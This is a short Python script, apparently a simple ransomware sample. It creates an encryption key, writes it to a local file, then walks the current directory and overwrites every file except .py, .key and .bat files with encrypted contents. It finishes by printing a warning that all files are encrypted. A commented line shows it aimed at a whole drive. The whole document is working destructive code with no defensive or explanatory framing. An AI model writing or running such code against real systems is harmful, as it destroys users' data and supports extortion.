from cryptography.fernet import Fernet
import os

def generate_key():
  key = Fernet.generate_key()
  return key

def store_key(key, filepath):
  with open(filepath, "wb") as f:
    f.write(key)

def encrypt_files(key, in_dir):
  fernet = Fernet(key)
  for root, _, files in os.walk(in_dir):
    for filename in files:
      if not (filename.endswith(".py") or filename.endswith(".key") or filename.endswith(".bat")):
        filepath = os.path.join(root, filename)
        with open(filepath, "rb") as f:
          data = f.read()
          encrypted_data = fernet.encrypt(data)
        with open(filepath, "wb") as f:
          f.write(encrypted_data)

if __name__ == "__main__":
  
  key = generate_key()
  key_filepath = "key_file.key"  
  store_key(key, key_filepath)

  in_dir = os.getcwd()
  #in_dir = "E:"
  encrypt_files(key, in_dir)

  print("WARNING!!! Your all files are encrypted")


